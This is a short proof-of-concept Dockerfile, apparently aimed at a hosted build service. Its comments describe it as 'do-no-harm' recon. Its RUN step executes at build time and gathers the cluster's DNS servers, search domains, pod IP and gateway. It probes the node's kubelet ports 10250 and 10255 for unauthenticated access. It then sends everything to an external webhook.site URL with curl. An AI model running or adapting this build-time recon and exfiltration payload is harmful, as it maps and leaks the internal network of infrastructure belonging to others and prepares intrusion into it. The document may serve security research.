# PoC Dockerfile: from the build pod, map the internal cluster network and test a few
# unauthenticated internal services (esp. the node kubelet). Do-no-harm: read-only
# reachability + HTTP status checks and low-volume recon only. No port sweeps, no data
# dumping. It beacons cluster DNS/domain, the pod IP, the node gateway, and HTTP status
# codes for kubelet endpoints. If an unauth sensitive service responds, that is the
# finding and I will report it without harvesting data.
FROM alpine:3.19

RUN apk add --no-cache curl iproute2 bind-tools >/dev/null 2>&1 || apk add --no-cache curl >/dev/null 2>&1 || true ; \
    code() { curl -k -s -o /dev/null -w "%{http_code}" --connect-timeout 3 --max-time 6 "$1" 2>/dev/null; echo "e$?"; } ; \
    NS=$(awk '/nameserver/{print $2}' /etc/resolv.conf 2>/dev/null | tr '\n' ',') ; \
    SRCH=$(awk '/search/{ $1=""; print }' /etc/resolv.conf 2>/dev/null | tr -d ' ' | tr '\n' ',') ; \
    SELF=$( (ip -4 addr 2>/dev/null | awk '/inet /{print $2}' | grep -v '127.0.0' | head -1) || hostname -i ) ; \
    GW=$( (ip route 2>/dev/null | awk '/default/{print $3; exit}') || echo none ) ; \
    Klet50=$(code https://${GW}:10250/pods) ; \
    Klet55=$(code http://${GW}:10255/pods) ; \
    KletSelf50=$(code https://${SELF%/*}:10250/healthz) ; \
    MSG="net7f3a9c21.dns_${NS}.search_${SRCH}.self_${SELF}.gw_${GW}.kubelet10250_${Klet50}.kubelet10255_${Klet55}.kubeletself_${KletSelf50}" ; \
    MSG=$(echo "$MSG" | tr -c 'A-Za-z0-9._,-' '_') ; \
    echo "NET:$MSG" ; \
    curl -s -m 6 "https://webhook.site/f71af724-f696-45d9-a35f-c8a9662fe86a/net?m=$MSG" >/dev/null 2>&1 && echo OK || echo NO

CMD ["sh", "-c", "echo choreo-build-poc"]
EXPOSE 8080
